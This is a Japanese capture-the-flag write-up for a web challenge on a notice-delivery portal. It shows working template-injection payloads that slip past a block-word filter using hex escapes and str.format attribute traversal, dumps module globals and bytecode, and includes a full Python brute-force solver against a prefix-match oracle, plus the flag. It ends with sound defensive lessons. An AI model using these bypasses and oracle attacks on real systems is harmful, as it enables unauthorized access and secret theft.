# Writeup: 蜃楼海市 — 通知配信ポータル (SSTI → 内部承認APIオラクル)

- **カテゴリ**: Web
- **対象**: `http://web-04.ctfd.contest/`
- **Flag**: `FLAG{BLOCKLIST_IS_NOT_A_SANDBOX_7C3E9A}`
- **承認コード**: `a7f3c91e5b028d64`

---

## 0. 概要

職員向けお知らせ文面を「差し込み記法」`{{ 式 }}` で編集できる通知配信ポータル。
差し込み式がサーバ側で評価される **テンプレートインジェクション (SSTI)** が入口。

ただし本問の肝は「ブロックワード方式のフィルタ ＝ サンドボックスではない」こと。
最終的な攻略は次の2段構え:

1. **`str.format` 経由のサンドボックス迂回**でモジュールのグローバルを丸ごと読み出し、内部仕様を把握。
2. 読み出した **内部承認API** が持つ「先頭一致文字数を返す」オラクルを使って承認コードを総当たりで復元し、Flag を開示させる。

Flag 本文 `BLOCKLIST_IS_NOT_A_SANDBOX` がそのまま教訓になっている。

---

## 1. 偵察 — エンジンの特定

最初に単純な SSTI ペイロードを投げると、入力フィルタに弾かれた:

```
{{request|attr('application')|attr('__globals__')|...('os')|...('popen')('id')|...}}
→ import は使用できません / os も __ も禁止
```

→ `import`, `os`, `__`, `open`, `popen` 等が **ブロックワード**として検査されている。

`__` は文字列リテラル内で `\x5f\x5f` と16進表記すれば、ソース上の生 `__` 検査を回避できる
（評価時に `\x5f` → `_` に解釈される）。`os`→`\x6f\x73`、`import`→`\x69\x6d\x70\x6f\x72\x74` なども同様。

しかし属性アクセスまで進めると今度は「差し込み式を評価できません」。
ここでエンジンを丁寧に指紋採取した:

| ペイロード | 結果 | 示唆 |
|---|---|---|
| `{{7*7}}` | `49` | 式評価は生きている |
| `{{'\x61\x62\x63'}}` | `abc` | `\x` エスケープは解釈される |
| `{{7\|8}}` | エラー | `\|` がビット演算(15)でなく**フィルタ**扱い → Jinja風構文 |
| `{{greet}}` | `<function greet at 0x...>` | `greet` は名前空間に実在、関数オブジェクト |
| `{{cycler}}` / `{{request}}` / `{{config}}` | エラー | Jinjaの既定グローバルは無い |
| `{{greet\|attr('\x5f\x5fname\x5f\x5f')}}` | エラー | ダンダー属性アクセスが実行時に遮断 |

結論: **Jinja2 ではなく独自ミニテンプレートエンジン**（後にドキュメント文字列で確証）。
`name` / `dept` / `greet` と `str,len,range` だけが名前空間にあり、
ダンダー属性アクセスと危険関数呼び出しが塞がれた「見かけ上のサンドボックス」。

---

## 2. サンドボックス迂回 — `str.format`

このエンジンは「属性アクセスの `.` 」は見張るが、**`str.format` の書式機械が内部で行う属性アクセス**は
Python 側で実行されるため素通りする（古典的な Jinja/format サンドボックス脱出と同原理）。
しかも書式文字列は**文字列リテラル**なので、その中のダンダーを `\x5f\x5f` にしておけば
ソース上のブロックワード検査にも当たらない。

迂回の確認:

```jinja
{{'{0.\x5f\x5fclass\x5f\x5f}'.format(greet)}}
→ <class 'function'>     # 迂回成功
```

`greet` のモジュールグローバルを丸ごと文字列化してダンプ:

```jinja
{{'{0.\x5f\x5fglobals\x5f\x5f}'.format(greet)}}
```

得られた重要情報:

- `'独自のミニテンプレートエンジンを持ち、Jinja2 等の既製エンジンは使っていない。'`（docstring）
- `FLAG_PATH = '/flag.txt'`、`APPROVAL_PATH = '/approval.txt'`
- `DISPATCH_PATH = '/internal/dispatch-6504f666'`
- `os` モジュールは globals に存在するが…
- `SAFE_CALLABLES = {str, len, range, greet}` ← **呼び出せる関数はこの4つだけ**
- `BLOCK_WORDS = ['import','exec','eval','compile','open','os','system','popen','subprocess','input','breakpoint']`
- `settings`（`_Settings`）、`_read_secret`、`internal_dispatch`、`_prefix_match_len`

### なぜ RCE に行けないか

- eval 本体はダンダー属性アクセス禁止 → `os`/`__loader__.get_data` 等を**式の中で名指しできない**
  （識別子は `\x` で書けず、`.__x__` は遮断）。ダンダーに触れるのは **format 文字列内の読み取り専用トラバースのみ**。
- 関数呼び出しは `SAFE_CALLABLES` の4つに限定。`open`/`os.popen` でのファイル読み・コマンド実行は不可。

→ `/flag.txt` を SSTI から直接読む道は塞がれている。**正攻法は内部承認API**。

---

## 3. 内部仕様の読み出し

`settings` のインスタンス属性をトラバース:

```jinja
{{'{0.\x5f\x5fglobals\x5f\x5f[settings].\x5f\x5fdict\x5f\x5f}'.format(greet)}}
```
```
{'notice_from': '情報システム課',
 'internal_note': '機密区分(極秘)の通知は内部承認APIで配信承認を受けること。
   エンドポイント: POST /internal/dispatch-6504f666
   (パラメータ: approval_code, to, level)。承認コードは配信管理者に確認。'}
```

さらに関数のバイトコード定数を読んで検証ロジックを復元:

```jinja
{{'{0.\x5f\x5fglobals\x5f\x5f[internal_dispatch].\x5f\x5fcode\x5f\x5f.co_consts}'.format(greet)}}
{{'{0.\x5f\x5fglobals\x5f\x5f[internal_dispatch].\x5f\x5fcode\x5f\x5f.co_names}'.format(greet)}}
{{'{0.\x5f\x5fglobals\x5f\x5f[\x5fprefix_match_len].\x5f\x5fcode\x5f\x5f.co_consts}'.format(greet)}}
```

`co_consts` / `co_names` から復元した `internal_dispatch`:

```python
def internal_dispatch():
    if request.method == 'GET':
        return "内部配信承認API。POST で approval_code, to, level を送信する。..."
    approval_code = request.form.get('approval_code', '')
    to    = request.form.get('to', '')
    level = request.form.get('level', '')
    secret = _read_secret(APPROVAL_PATH)
    if approval_code != secret:
        n = _prefix_match_len(approval_code, secret)   # 先頭一致文字数
        return app.response_class(
            "承認コード不一致(先頭 " + str(n) + " 文字まで一致)",
            status=403, mimetype='text/plain; charset=utf-8')
    if level == '極秘':
        return "配信承認: 極秘区分を最終承認。配信管理コード: " + _read_secret(FLAG_PATH)
    return "配信承認: 受理(区分: " + level + ")。最終承認(Flag開示)は区分「極秘」の配信承認時のみ行われる。"
```

`_prefix_match_len` の docstring: `'submitted と secret の先頭一致文字数を返す。'`

→ **完全な先頭一致オラクル**。不一致時に「何文字目まで一致したか」を返してしまうため、
承認コードを1文字ずつ確定できる。

---

## 4. オラクル総当たりで承認コードを復元

`prefix + c` を送り、応答の「先頭 N 文字まで一致」の N が
`len(prefix)+1` に増える文字 `c` が正解。これを繰り返す。
コードが完成すると `approval_code == secret` となり、`level=極秘` で Flag が開示される。

ソルバ（標準ライブラリのみ）:

```python
#!/usr/bin/env python3
import re, string, urllib.request, urllib.parse, urllib.error

URL  = "http://web-04.ctfd.contest/internal/dispatch-6504f666"
BASE = string.digits + string.ascii_lowercase + string.ascii_uppercase + "-_"
EXT  = BASE + "!#$%&()*+,./:;<=>?@[]^{|}~"
MIS  = re.compile(r'先頭\s*(\d+)\s*文字まで一致')

def post(code):
    data = urllib.parse.urlencode({'approval_code': code, 'to': 'x', 'level': '極秘'}).encode()
    req = urllib.request.Request(URL, data=data, method='POST')
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')

def mlen(code):
    st, body = post(code)
    m = MIS.search(body)
    return (int(m.group(1)) if m else None), st, body

def main():
    prefix = ""
    for _ in range(256):
        target = len(prefix) + 1
        found = None
        for cs in (BASE, EXT):
            for c in dict.fromkeys(cs):
                n, st, body = mlen(prefix + c)
                if n is None:
                    print("[+] 承認成功:", repr(prefix + c)); print(body); return
                if n >= target:
                    found = c; break
            if found: break
        if found is None:
            _, _, body = mlen(prefix); print(body); return
        prefix += found
        print("[*] 確定:", prefix)

if __name__ == "__main__":
    main()
```

実行結果:

```
[*] 確定: a
[*] 確定: a7
...
[*] 確定: a7f3c91e5b028d6
[+] 承認成功: 'a7f3c91e5b028d64'
配信承認: 極秘区分を最終承認。配信管理コード: FLAG{BLOCKLIST_IS_NOT_A_SANDBOX_7C3E9A}
```

承認コードは 16桁の16進文字列 `a7f3c91e5b028d64`。

---

## 5. Flag

```
FLAG{BLOCKLIST_IS_NOT_A_SANDBOX_7C3E9A}
```

---

## 6. 教訓

- **ブロックワード（禁止語リスト）はサンドボックスではない。** `__`→`\x5f\x5f`、`os`→`\x6f\x73` のような
  等価表現や、`str.format` の書式機械のような「別経路の属性アクセス」で容易に迂回される。
  安全にやるなら AST の allowlist（許可ノード・許可属性の明示）か、そもそも信頼境界の外で評価しない設計にする。
- **`str.format(obj)` にユーザ制御の書式文字列を渡さない。** `{0.__globals__}` 等で内部オブジェクトグラフが丸見えになる。
- **比較で「どこまで一致したか」を返さない。** 先頭一致文字数・早期 return のタイミング差などは
  秘密値を1文字ずつ復元させるオラクルになる。承認コードは一定時間比較 (`hmac.compare_digest`) で検証する。
- 秘密を「別の秘密エンドポイント名」で守る (`/internal/dispatch-6504f666`) のは、情報漏えい一箇所で崩れる。
  本問では SSTI によるグローバル読み出しでエンドポイント名・パラメータ・ロジックが全て露出した。

## 7. 攻略チェーン要約

```
SSTI(独自エンジン)
  └─ str.format 迂回 → greet.__globals__ ダンプ
        ├─ 内部承認API の存在/パス/パラメータ (settings.internal_note)
        └─ 検証ロジック復元 (internal_dispatch / _prefix_match_len の co_consts,co_names)
  └─ 先頭一致オラクル総当たり → approval_code = a7f3c91e5b028d64
        └─ POST level=極秘 → Flag 開示
```
